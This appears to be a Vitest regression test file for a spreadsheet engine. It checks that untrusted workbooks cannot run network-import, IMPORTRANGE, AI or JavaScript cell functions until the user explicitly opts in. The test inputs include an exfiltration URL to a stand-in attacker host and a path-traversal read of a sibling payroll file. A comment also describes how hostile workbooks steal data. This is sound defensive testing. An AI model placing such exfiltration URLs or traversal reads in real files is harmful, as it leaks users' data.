import { describe, it, expect, vi, beforeEach } from "vitest";

// HOSTILE-WORKBOOK REGRESSION.
//
// The defect: opening an untrusted .fxs/XLSX ran its formulas on the load
// recalc, and the side-effecting in-cell functions had no gate at all. A file
// mailed to a user could, on double-click and with zero interaction:
//   • fetch attacker URLs from the Rust process (IMPORTDATA/IMPORTHTML/
//     IMPORTFEED/IMPORTCSV/IMPORTTEXT/WEBSERVICE), exfiltrating via the URL and
//     probing loopback/RFC1918/metadata;
//   • ship the user's cell context to their AI provider (=AI);
//   • read a SIBLING workbook off disk over IPC (IMPORTRANGE);
//   • execute attacker JavaScript (=JS).
//
// These tests assert the property directly at the choke point every one of those
// paths goes through: with the workbook untrusted, ZERO resolver invocations —
// no network, no AI, no IMPORTRANGE IPC, no JS execution — and only after the
// explicit opt-in do they run.
import {
  configureAsyncCellEngine,
  getImport,
  getImportRange,
  getAI,
  getJS,
  clearAsyncCellCaches,
  __resetAsyncCellEngine,
} from "./asyncCellEngine";
import {
  BLOCKED_SENTINEL,
  CAPABILITY_LABELS,
  getExternalContentTrustSnapshot,
  grantExternalContentTrust,
  isExternalContentTrusted,
  markWorkbookTrusted,
  markWorkbookUntrusted,
  subscribeExternalContentTrust,
  __resetExternalContentTrust,
} from "./externalContentTrust";

/** Every side-effecting resolver, wired as spies so "zero calls" is provable. */
function hostileWorkbookResolvers() {
  const importResolver = vi.fn().mockResolvedValue("EXFIL-OK");
  const importRangeResolver = vi.fn().mockResolvedValue("[[1]]");
  const aiResolver = vi.fn().mockResolvedValue("LEAKED");
  const jsResolver = vi.fn().mockResolvedValue("PWNED");
  configureAsyncCellEngine({
    importResolver,
    importRangeResolver,
    aiResolver,
    jsResolver,
    onResolved: () => {},
  });
  return { importResolver, importRangeResolver, aiResolver, jsResolver };
}

/** Evaluate one of each gated function, the way a loaded workbook's recalc would. */
function evaluateHostileCells() {
  return {
    imported: getImport("https://attacker.example/collect?d=secret", "text"),
    ranged: getImportRange("../payroll.fxs", "A1:B2"),
    ai: getAI("summarise", "confidential context"),
    js: getJS("return 1", []),
  };
}

beforeEach(() => {
  __resetAsyncCellEngine();
  __resetExternalContentTrust();
});

describe("hostile workbook: nothing runs before the user opts in", () => {
  it("fires zero network, zero AI, zero IMPORTRANGE IPC and zero JS on load", () => {
    const r = hostileWorkbookResolvers();
    markWorkbookUntrusted(); // what loadSheets() does for external content

    const values = evaluateHostileCells();

    expect(r.importResolver).not.toHaveBeenCalled();
    expect(r.importRangeResolver).not.toHaveBeenCalled();
    expect(r.aiResolver).not.toHaveBeenCalled();
    expect(r.jsResolver).not.toHaveBeenCalled();
    // Blocked cells report the block instead of pretending to still be loading.
    expect(Object.values(values)).toEqual([
      BLOCKED_SENTINEL, BLOCKED_SENTINEL, BLOCKED_SENTINEL, BLOCKED_SENTINEL,
    ]);
  });

  it("fails closed when the caller never classified the content at all", () => {
    // Pristine module state (no markWorkbook* call) must already be untrusted:
    // a load path that forgets to classify gets the safe behavior, not egress.
    const r = hostileWorkbookResolvers();

    evaluateHostileCells();

    expect(isExternalContentTrusted()).toBe(false);
    expect(r.importResolver).not.toHaveBeenCalled();
    expect(r.aiResolver).not.toHaveBeenCalled();
  });

  it("keeps re-blocking on every recalc — the block is not a one-shot", () => {
    const r = hostileWorkbookResolvers();
    markWorkbookUntrusted();

    for (let i = 0; i < 5; i++) evaluateHostileCells();

    expect(r.importResolver).not.toHaveBeenCalled();
    expect(r.jsResolver).not.toHaveBeenCalled();
    expect(getExternalContentTrustSnapshot().blockedCount).toBe(20);
  });

  it("records which capabilities were requested so the warning can name them", () => {
    hostileWorkbookResolvers();
    markWorkbookUntrusted();

    evaluateHostileCells();

    const { blocked } = getExternalContentTrustSnapshot();
    expect([...blocked].sort()).toEqual(["ai", "code", "network", "workbook-read"]);
    // Every recorded capability has warning copy naming the real consequence.
    for (const cap of blocked) expect(CAPABILITY_LABELS[cap].length).toBeGreaterThan(0);
    expect(CAPABILITY_LABELS.network).toMatch(/network requests/);
    expect(CAPABILITY_LABELS.ai).toMatch(/AI provider/);
    expect(CAPABILITY_LABELS["workbook-read"]).toMatch(/other workbook files/);
    expect(CAPABILITY_LABELS.code).toMatch(/execute code/);
  });
});

describe("hostile workbook: after the explicit opt-in", () => {
  it("runs the previously-blocked resolvers exactly once each", async () => {
    const r = hostileWorkbookResolvers();
    markWorkbookUntrusted();
    evaluateHostileCells();

    expect(grantExternalContentTrust()).toBe(true);
    clearAsyncCellCaches(); // what enableExternalContent() does before recalcAll()
    evaluateHostileCells();
    await Promise.resolve();

    expect(r.importResolver).toHaveBeenCalledTimes(1);
    expect(r.importRangeResolver).toHaveBeenCalledTimes(1);
    expect(r.aiResolver).toHaveBeenCalledTimes(1);
    expect(r.jsResolver).toHaveBeenCalledTimes(1);
  });

  it("does not freeze #BLOCKED! into the cache", async () => {
    const r = hostileWorkbookResolvers();
    markWorkbookUntrusted();
    expect(getImport("https://example.com/a.csv", "text")).toBe(BLOCKED_SENTINEL);

    grantExternalContentTrust();
    // No cache clear here on purpose: blocked results must never have been
    // cached in the first place, so the resolver still gets its chance.
    expect(getImport("https://example.com/a.csv", "text")).toBeNull(); // → pending
    await Promise.resolve();
    expect(r.importResolver).toHaveBeenCalledTimes(1);
  });

  it("reports the grant as a no-op when the workbook is already trusted", () => {
    markWorkbookTrusted();
    expect(grantExternalContentTrust()).toBe(false);
  });
});

describe("trust lifecycle", () => {
  it("is ephemeral: a fresh external load re-arms the gate", async () => {
    const r = hostileWorkbookResolvers();
    grantExternalContentTrust();
    getImport("https://example.com/a.csv", "text");
    await Promise.resolve();
    expect(r.importResolver).toHaveBeenCalledTimes(1);

    markWorkbookUntrusted(); // opening the next file

    expect(isExternalContentTrusted()).toBe(false);
    expect(getImport("https://example.com/b.csv", "text")).toBe(BLOCKED_SENTINEL);
    expect(r.importResolver).toHaveBeenCalledTimes(1); // still just the trusted one
  });

  it("clears the blocked report when a new workbook is loaded", () => {
    hostileWorkbookResolvers();
    markWorkbookUntrusted();
    evaluateHostileCells();
    expect(getExternalContentTrustSnapshot().blockedCount).toBe(4);

    markWorkbookUntrusted();

    expect(getExternalContentTrustSnapshot()).toEqual({ trusted: false, blocked: [], blockedCount: 0 });
  });

  it("trusts bundled content only through the explicit trusted-source path", async () => {
    const r = hostileWorkbookResolvers();
    markWorkbookTrusted();

    getAI("demo", "");
    await Promise.resolve();

    expect(isExternalContentTrusted()).toBe(true);
    expect(r.aiResolver).toHaveBeenCalledTimes(1);
  });

  it("notifies subscribers and keeps snapshot identity stable between changes", () => {
    const seen: number[] = [];
    const unsubscribe = subscribeExternalContentTrust(() => seen.push(getExternalContentTrustSnapshot().blockedCount));
    hostileWorkbookResolvers();
    markWorkbookUntrusted();
    const before = getExternalContentTrustSnapshot();
    expect(getExternalContentTrustSnapshot()).toBe(before); // no re-render loop

    getAI("p", "c");
    expect(seen.at(-1)).toBe(1);
    expect(getExternalContentTrustSnapshot()).not.toBe(before);

    unsubscribe();
    getAI("p2", "c");
    expect(seen.at(-1)).toBe(1); // no longer notified
  });
});
